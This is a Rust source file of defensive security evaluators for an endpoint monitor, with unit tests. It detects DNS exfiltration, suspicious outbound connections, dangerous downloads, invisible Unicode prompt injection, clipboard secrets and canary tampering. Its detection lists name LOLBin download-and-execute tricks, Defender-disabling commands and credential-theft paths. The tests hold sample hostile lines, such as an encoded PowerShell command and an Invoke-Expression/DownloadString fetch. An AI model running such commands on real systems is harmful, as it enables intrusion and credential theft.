//! Deterministic Aegis 2.0 security evaluators (pure functions, zero LLM calls).

use super::{ClipboardHit, ExposedRule, SecurityAction, SecurityPolicy, ThreatSeverity};
use crate::privacy::scanner::scan_deterministic_secret_spans;
use sha2::{Digest, Sha256};
use std::collections::BTreeMap;
use std::net::IpAddr;

const SUSPICIOUS_C2_PORTS: &[u16] = &[4444, 1337, 5555, 6666, 31337];

const LOLBIN_CMD_PATTERNS: &[&str] = &[
    "-enc ",
    "-enc\t",
    "encodedcommand",
    "frombase64string",
    "downloadstring",
    "invoke-expression",
    "iex ",
    "iex(",
    "mshta ",
    "certutil -urlcache",
    "bitsadmin /transfer",
    "rundll32 javascript:",
];

const DANGEROUS_SCRIPT_PATTERNS: &[&str] = &[
    "add-mppreference",
    "set-mppreference",
    "disablerealtimemonitoring",
    "invoke-expression",
    "frombase64string",
    "encodedcommand",
    "downloadstring",
    "schtasks /create",
    "currentversion\\run",
    "login data",
    ".ssh\\id_",
    ".aws\\credentials",
    "mimikatz",
    "sekurlsa",
];

const RISKY_EXEC_EXTS: &[&str] = &[
    ".exe", ".msi", ".ps1", ".bat", ".cmd", ".vbs", ".hta", ".lnk", ".scr", ".js", ".jse", ".wsf",
];

const DOUBLE_EXT_BAIT: &[&str] = &[
    ".pdf.exe", ".docx.js", ".doc.exe", ".txt.lnk", ".png.scr", ".jpg.exe", ".xlsx.exe",
    ".zip.lnk", ".pdf.scr",
];

const BENIGN_DNS_SUFFIXES: &[&str] = &[
    "cloudfront.net",
    "akamaiedge.net",
    "akamai.net",
    "akamaized.net",
    "googleusercontent.com",
    "googleapis.com",
    "gstatic.com",
    "microsoft.com",
    "windowsupdate.com",
    "msedge.net",
    "azureedge.net",
    "trafficmanager.net",
    "github.com",
    "githubusercontent.com",
    "cloudflare.com",
    "cloudflare.net",
    "fastly.net",
    "amazonaws.com",
    "tailscale.com",
    "apple.com",
    "icloud.com",
    "x.com",
    "twimg.com",
    "telegram.org",
    "pypi.org",
    "pythonhosted.org",
    "crates.io",
    "npmjs.org",
    "openai.com",
    "anthropic.com",
    "huggingface.co",
    "arxiv.org",
    "google.com",
];

/// Shannon entropy in bits per character.
pub fn shannon_entropy(s: &str) -> f64 {
    if s.is_empty() {
        return 0.0;
    }
    let mut counts: BTreeMap<char, usize> = BTreeMap::new();
    let mut total = 0usize;
    for ch in s.chars() {
        *counts.entry(ch).or_insert(0) += 1;
        total += 1;
    }
    let len_f = total as f64;
    let mut entropy = 0.0;
    for &c in counts.values() {
        let p = (c as f64) / len_f;
        entropy -= p * p.log2();
    }
    entropy
}

/// Detect invisible Unicode prompt-injection payloads (Tag chars, BiDi overrides, ZW clusters).
pub fn detect_invisible_prompt_injection(text: &str) -> Option<(usize, String)> {
    let mut tag_chars = 0usize;
    let mut bidi_chars = 0usize;
    let mut zw_chars = 0usize;
    for ch in text.chars() {
        let cp = ch as u32;
        if (0xE0000..=0xE007F).contains(&cp) {
            tag_chars += 1;
        } else if (0x202A..=0x202E).contains(&cp) || (0x2066..=0x2069).contains(&cp) {
            bidi_chars += 1;
        } else if matches!(cp, 0x200B..=0x200D | 0x2060) {
            zw_chars += 1;
        }
    }
    if tag_chars > 0 {
        return Some((
            tag_chars + bidi_chars + zw_chars,
            format!("Unicode Tag injection chars detected ({tag_chars})"),
        ));
    }
    if bidi_chars > 0 {
        return Some((
            bidi_chars + zw_chars,
            format!("Unicode BiDi override chars detected ({bidi_chars})"),
        ));
    }
    if zw_chars >= 4 {
        return Some((
            zw_chars,
            format!("Hidden zero-width character cluster detected ({zw_chars})"),
        ));
    }
    None
}

/// Detect covert DNS tunneling / encoded subdomain exfiltration.
pub fn evaluate_dns_exfiltration(domain: &str) -> Option<(ThreatSeverity, SecurityAction, String)> {
    let clean = domain.trim().trim_end_matches('.').to_ascii_lowercase();
    if clean.is_empty() || !clean.contains('.') {
        return None;
    }
    if clean.ends_with(".local") || clean.ends_with(".arpa") || clean.ends_with(".internal") {
        return None;
    }
    for suffix in BENIGN_DNS_SUFFIXES {
        if clean == *suffix || clean.ends_with(&format!(".{suffix}")) {
            return None;
        }
    }
    let labels: Vec<&str> = clean.split('.').collect();
    if labels.len() < 3 {
        return None;
    }
    // Inspect all subdomain labels excluding the registrable parent (last 2 labels).
    for label in &labels[..labels.len() - 2] {
        let len = label.len();
        if len < 24 {
            continue;
        }
        let entropy = shannon_entropy(label);
        let hex_or_b32 = label
            .bytes()
            .all(|b| b.is_ascii_hexdigit() || b.is_ascii_uppercase() || b == b'-');
        if entropy >= 3.6 || (len >= 32 && hex_or_b32) {
            return Some((
                ThreatSeverity::High,
                SecurityAction::AlertOwner,
                format!("High-entropy subdomain ({len} chars, H={entropy:.2}) in {clean}"),
            ));
        }
    }
    None
}

fn is_non_public_ip(ip_str: &str) -> bool {
    let trimmed = ip_str.trim();
    if trimmed.is_empty() || trimmed == "*" || trimmed == "::" || trimmed == "0.0.0.0" {
        return true;
    }
    let Ok(ip) = trimmed.parse::<IpAddr>() else {
        return false;
    };
    match ip {
        IpAddr::V4(v4) => {
            let o = v4.octets();
            v4.is_loopback()
                || v4.is_private()
                || v4.is_link_local()
                || v4.is_multicast()
                || v4.is_unspecified()
                // Tailscale CGNAT 100.64.0.0/10
                || (o[0] == 100 && (64..=127).contains(&o[1]))
        }
        IpAddr::V6(v6) => {
            let seg0 = v6.segments()[0];
            v6.is_loopback()
                || v6.is_unspecified()
                || v6.is_multicast()
                // Unique local fc00::/7 or link-local fe80::/10
                || (seg0 & 0xfe00) == 0xfc00
                || (seg0 & 0xffc0) == 0xfe80
        }
    }
}

fn is_risky_path(exe_path: &str) -> bool {
    let lower = exe_path.to_ascii_lowercase().replace('/', "\\");
    lower.contains("\\temp\\")
        || lower.contains("\\downloads\\")
        || lower.contains("\\users\\public\\")
        || lower.contains("\\appdata\\local\\temp\\")
}

fn is_trusted_install_path(exe_path: &str) -> bool {
    let lower = exe_path.to_ascii_lowercase().replace('/', "\\");
    lower.starts_with("c:\\windows\\")
        || lower.starts_with("c:\\program files\\")
        || lower.starts_with("c:\\program files (x86)\\")
}

fn has_lolbin_cmdline(cmdline: &str) -> bool {
    let lower = cmdline.to_ascii_lowercase();
    LOLBIN_CMD_PATTERNS.iter().any(|p| lower.contains(p))
}

/// Evaluate an outbound TCP connection using policy, IOCs, path heuristics, and First-Seen drift.
pub fn evaluate_outbound_connection(
    proc_name: &str,
    exe_path: &str,
    cmdline: &str,
    remote_ip: &str,
    remote_port: u16,
    is_first_seen: bool,
    policy: &SecurityPolicy,
) -> Option<(ThreatSeverity, SecurityAction, String)> {
    let ip = remote_ip.trim();
    if is_non_public_ip(ip) {
        return None;
    }

    let graded_critical_action = if policy.response_mode == "graded" {
        SecurityAction::SuspendProcess
    } else {
        SecurityAction::AlertOwner
    };

    if policy.known_bad_ips.contains(ip) {
        return Some((
            ThreatSeverity::Critical,
            graded_critical_action,
            format!("Outbound connection to known-bad IOC IP {ip}:{remote_port} by {proc_name}"),
        ));
    }

    let risky_loc = is_risky_path(exe_path);
    let lolbin = has_lolbin_cmdline(cmdline);
    if risky_loc && lolbin {
        return Some((
            ThreatSeverity::Critical,
            graded_critical_action,
            format!("Temp/Downloads binary {proc_name} with suspicious encoded/LOLBin cmdline -> {ip}:{remote_port}"),
        ));
    }

    let allow_ip = policy.allowlisted_remote_ips.contains(ip);
    let allow_proc = policy.is_process_allowlisted(proc_name);
    if allow_ip && !lolbin {
        return None;
    }

    if SUSPICIOUS_C2_PORTS.contains(&remote_port) && !allow_proc {
        return Some((
            ThreatSeverity::High,
            SecurityAction::AlertOwner,
            format!("Non-allowlisted {proc_name} connected to suspicious C2 port {ip}:{remote_port}"),
        ));
    }

    if risky_loc && !allow_proc {
        return Some((
            ThreatSeverity::High,
            SecurityAction::AlertOwner,
            format!("Binary in Temp/Downloads/Public ({proc_name}) connecting outbound to {ip}:{remote_port}"),
        ));
    }

    if lolbin && !allow_proc {
        return Some((
            ThreatSeverity::Medium,
            SecurityAction::AlertOwner,
            format!("Suspicious encoded/LOLBin command line in {proc_name} connecting to {ip}:{remote_port}"),
        ));
    }

    if is_first_seen && !allow_proc && !exe_path.trim().is_empty() && !is_trusted_install_path(exe_path) {
        return Some((
            ThreatSeverity::Medium,
            SecurityAction::AlertOwner,
            format!("First-seen outbound destination {ip}:{remote_port} by non-allowlisted process {proc_name}"),
        ));
    }

    None
}

/// Evaluate a downloaded file artifact via Defender verdict, script patterns, MOTW, and injection scan.
pub fn evaluate_download_artifact(
    file_name: &str,
    content_sample: &str,
    has_motw: bool,
    signed_valid: Option<bool>,
    defender_clean: Option<bool>,
) -> Option<(ThreatSeverity, SecurityAction, String)> {
    if defender_clean == Some(false) {
        return Some((
            ThreatSeverity::Critical,
            SecurityAction::QuarantineWarn,
            format!("Windows Defender flagged downloaded file as malicious: {file_name}"),
        ));
    }

    let lower_name = file_name.to_ascii_lowercase();
    if DOUBLE_EXT_BAIT.iter().any(|ext| lower_name.ends_with(ext)) {
        return Some((
            ThreatSeverity::High,
            SecurityAction::QuarantineWarn,
            format!("Suspicious double-extension bait file detected: {file_name}"),
        ));
    }

    let lower_content = content_sample.to_ascii_lowercase();
    for pat in DANGEROUS_SCRIPT_PATTERNS {
        if lower_content.contains(pat) {
            return Some((
                ThreatSeverity::High,
                SecurityAction::QuarantineWarn,
                format!("Dangerous script pattern '{pat}' found in {file_name}"),
            ));
        }
    }

    if let Some((_cnt, reason)) = detect_invisible_prompt_injection(content_sample) {
        return Some((
            ThreatSeverity::High,
            SecurityAction::QuarantineWarn,
            format!("{reason} in {file_name}"),
        ));
    }

    let is_exec = RISKY_EXEC_EXTS.iter().any(|ext| lower_name.ends_with(ext));
    if is_exec && has_motw && signed_valid == Some(false) {
        return Some((
            ThreatSeverity::High,
            SecurityAction::QuarantineWarn,
            format!("Unsigned internet-downloaded executable/script (MOTW present): {file_name}"),
        ));
    }

    if is_exec && signed_valid == Some(false) {
        return Some((
            ThreatSeverity::Medium,
            SecurityAction::AlertOwner,
            format!("Unsigned local executable/script: {file_name}"),
        ));
    }

    None
}

/// Inspect clipboard text for secrets, corp terms, or invisible prompt injections.
/// Returns a redacted summary + SHA-256 only; raw secret text is NEVER retained.
pub fn evaluate_clipboard_text(text: &str, corp_terms: &[String]) -> Option<ClipboardHit> {
    if text.trim().is_empty() {
        return None;
    }
    let spans = scan_deterministic_secret_spans(text);
    let lower = text.to_ascii_lowercase();
    let corp_hit = corp_terms
        .iter()
        .any(|t| !t.trim().is_empty() && lower.contains(&t.trim().to_ascii_lowercase()));
    let inv_hit = detect_invisible_prompt_injection(text);

    if spans.is_empty() && !corp_hit && inv_hit.is_none() {
        return None;
    }

    let mut hasher = Sha256::new();
    hasher.update(text.as_bytes());
    let sha256 = hex::encode(hasher.finalize());

    let (kind, label) = if !spans.is_empty() {
        (
            "secret_span".to_string(),
            format!("{} secret/PII span(s) detected [redacted]", spans.len()),
        )
    } else if corp_hit {
        (
            "corp_term".to_string(),
            "confidential term detected [redacted]".to_string(),
        )
    } else {
        (
            "invisible_injection".to_string(),
            inv_hit.as_ref().map(|x| x.1.clone()).unwrap_or_default(),
        )
    };

    Some(ClipboardHit {
        kind,
        sha256,
        redacted_label: label,
        invisible_chars_count: inv_hit.map(|x| x.0).unwrap_or(0),
    })
}

/// Compute host posture score separating confirmed incidents from hardening recommendations.
pub fn evaluate_host_posture(
    defender_ok: bool,
    tamper_ok: bool,
    fw_all_enabled: bool,
    exposed_rules: &[ExposedRule],
    persistence_diffs: &[String],
) -> (u8, Vec<String>, Vec<String>) {
    let mut score: i32 = 100;
    let mut incidents = Vec::new();
    let mut recs = Vec::new();

    if !defender_ok {
        score -= 40;
        incidents.push("Windows Defender real-time protection is disabled".to_string());
    }
    if !fw_all_enabled {
        score -= 30;
        incidents.push("One or more Windows Firewall profiles are disabled".to_string());
    }
    for diff in persistence_diffs {
        score -= 10;
        incidents.push(format!("Unexpected persistence entry changed: {diff}"));
    }
    if !tamper_ok {
        score -= 10;
        recs.push("Enable Windows Defender Tamper Protection".to_string());
    }
    for rule in exposed_rules {
        score -= 8;
        recs.push(format!(
            "Review firewall rule '{}' (port {}, profile={}, remote={}): {}",
            rule.display_name, rule.local_port, rule.profile, rule.remote_address, rule.recommendation
        ));
    }

    (score.clamp(0, 100) as u8, incidents, recs)
}

/// Detect tampering or removal of honey-token decoys and monitored key files.
pub fn evaluate_canary_change(
    path: &str,
    old_len: u64,
    old_mtime: i64,
    new_len: u64,
    new_mtime: i64,
    exists: bool,
) -> Option<(ThreatSeverity, SecurityAction, String)> {
    if !exists {
        return Some((
            ThreatSeverity::Critical,
            SecurityAction::AlertOwner,
            format!("Monitored credential/canary file disappeared: {path}"),
        ));
    }
    if old_len != new_len || old_mtime != new_mtime {
        return Some((
            ThreatSeverity::Critical,
            SecurityAction::AlertOwner,
            format!(
                "Monitored credential/canary file modified: {path} (len {old_len}->{new_len}, mtime {old_mtime}->{new_mtime})"
            ),
        ));
    }
    None
}

/// Detect tampering, removal, or (for dedicated honey-token decoys only) read-access `atime` jump.
pub fn evaluate_canary_access(
    path: &str,
    old_len: u64,
    old_mtime: i64,
    old_atime: i64,
    new_len: u64,
    new_mtime: i64,
    new_atime: i64,
    exists: bool,
    watch_read_access: bool,
) -> Option<(ThreatSeverity, SecurityAction, String)> {
    if let Some(hit) = evaluate_canary_change(path, old_len, old_mtime, new_len, new_mtime, exists) {
        return Some(hit);
    }
    if watch_read_access && old_atime > 0 && new_atime > old_atime {
        return Some((
            ThreatSeverity::Critical,
            SecurityAction::AlertOwner,
            format!(
                "Honey-token decoy read accessed (possible credential theft): {path} (atime {old_atime}->{new_atime})"
            ),
        ));
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::security::is_protected_system_process;

    #[test]
    fn dns_exfil_detects_entropy_and_skips_benign_cdn() {
        assert!(evaluate_dns_exfiltration("a8f9c2e4b7d1098a7c6e5f4d3b2a1908.evil-exfil.xyz").is_some());
        assert!(evaluate_dns_exfiltration("d111111abcdef8.cloudfront.net").is_none());
        assert!(evaluate_dns_exfiltration("api.github.com").is_none());
    }

    #[test]
    fn outbound_rules_enforce_graded_and_zero_fp_for_browser() {
        let pol = SecurityPolicy::default();
        let crit = evaluate_outbound_connection(
            "upd.exe",
            r"C:\Users\lilin\AppData\Local\Temp\upd.exe",
            "powershell -enc SQBFAFgA",
            "198.51.100.77",
            443,
            true,
            &pol,
        );
        assert_eq!(crit.map(|x| (x.0, x.1)), Some((ThreatSeverity::Critical, SecurityAction::SuspendProcess)));

        let first = evaluate_outbound_connection(
            "weird_tool.exe",
            r"C:\Users\lilin\Downloads\weird_tool.exe",
            "weird_tool.exe",
            "203.0.113.45",
            443,
            true,
            &pol,
        );
        assert_eq!(first.map(|x| x.0), Some(ThreatSeverity::High));

        let browser = evaluate_outbound_connection(
            "chrome.exe",
            r"C:\Program Files\Google\Chrome\Application\chrome.exe",
            "chrome.exe",
            "142.250.190.46",
            443,
            true,
            &pol,
        );
        assert!(browser.is_none());

        let wa = evaluate_outbound_connection(
            "WhatsApp.Root.exe",
            r"C:\Program Files\WindowsApps\5319275A.WhatsAppDesktop\WhatsApp.Root.exe",
            "WhatsApp.Root.exe",
            "57.144.151.32",
            443,
            true,
            &pol,
        );
        assert!(wa.is_none());

        let webview = evaluate_outbound_connection(
            "msedgewebview2.exe",
            r"C:\Program Files (x86)\Microsoft\EdgeWebView\Application\msedgewebview2.exe",
            "msedgewebview2.exe",
            "157.240.15.60",
            443,
            true,
            &pol,
        );
        assert!(webview.is_none());

        let unknown_user_dir = evaluate_outbound_connection(
            "drop.exe",
            r"C:\Users\lilin\AppData\Roaming\mystery\drop.exe",
            "drop.exe",
            "203.0.113.99",
            443,
            true,
            &pol,
        );
        assert_eq!(unknown_user_dir.map(|x| x.0), Some(ThreatSeverity::Medium));

        let mut pol_c2 = pol.clone();
        pol_c2.known_bad_ips.insert("198.51.100.200".into());
        let wa_c2 = evaluate_outbound_connection(
            "WhatsApp.Root.exe",
            r"C:\Program Files\WindowsApps\5319275A.WhatsAppDesktop\WhatsApp.Root.exe",
            "WhatsApp.Root.exe",
            "198.51.100.200",
            443,
            false,
            &pol_c2,
        );
        assert_eq!(wa_c2.map(|x| (x.0, x.1)), Some((ThreatSeverity::Critical, SecurityAction::SuspendProcess)));
    }

    #[test]
    fn clipboard_never_leaks_raw_secret() {
        let secret = "sk-proj-1234567890abcdefghijklmnop";
        let hit = evaluate_clipboard_text(secret, &[]).expect("must detect secret");
        assert_eq!(hit.kind, "secret_span");
        assert!(!hit.redacted_label.contains(secret));
        assert_eq!(hit.sha256.len(), 64);
    }

    #[test]
    fn download_and_invisible_injection_rules() {
        let bad = evaluate_download_artifact(
            "update.ps1",
            "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://x')",
            true,
            Some(false),
            Some(true),
        );
        assert_eq!(bad.map(|x| x.0), Some(ThreatSeverity::High));

        let tagged = format!("hello {}{}{}{}", '\u{E0069}', '\u{E0067}', '\u{E006E}', '\u{E006F}');
        let inj = evaluate_download_artifact("note.txt", &tagged, false, None, Some(true));
        assert_eq!(inj.map(|x| x.0), Some(ThreatSeverity::High));

        let clean = evaluate_download_artifact("README.md", "Normal documentation.", false, None, Some(true));
        assert!(clean.is_none());
    }

    #[test]
    fn posture_separates_incidents_and_recommendations() {
        let rules = vec![ExposedRule {
            name: "Ollama".into(),
            display_name: "Ollama 11434".into(),
            profile: "Any".into(),
            local_port: "11434".into(),
            remote_address: "Any".into(),
            recommendation: "Restrict to Private".into(),
        }];
        let (score, inc, rec) = evaluate_host_posture(true, true, true, &rules, &[]);
        assert_eq!(score, 92);
        assert!(inc.is_empty());
        assert_eq!(rec.len(), 1);
    }

    #[test]
    fn protected_pids_never_suspend() {
        assert!(is_protected_system_process(4, 9999, "System"));
        assert!(is_protected_system_process(9999, 9999, "custom.exe"));
        assert!(is_protected_system_process(1234, 9999, "ga-daemon.exe"));
        assert!(!is_protected_system_process(5555, 9999, "upd.exe"));
    }

    #[test]
    fn canary_change_detects_missing_and_modified() {
        assert!(evaluate_canary_change("a.ini", 10, 100, 10, 100, true).is_none());
        assert_eq!(
            evaluate_canary_change("a.ini", 10, 100, 12, 100, true).map(|x| x.0),
            Some(ThreatSeverity::Critical)
        );
        assert_eq!(
            evaluate_canary_change("a.ini", 10, 100, 0, 0, false).map(|x| x.0),
            Some(ThreatSeverity::Critical)
        );
        assert_eq!(
            evaluate_canary_access("aws_prod_backup.ini", 10, 100, 100, 10, 100, 105, true, true).map(|x| x.0),
            Some(ThreatSeverity::Critical)
        );
        assert!(evaluate_canary_access("backup.key", 10, 100, 100, 10, 100, 105, true, false).is_none());
    }
}
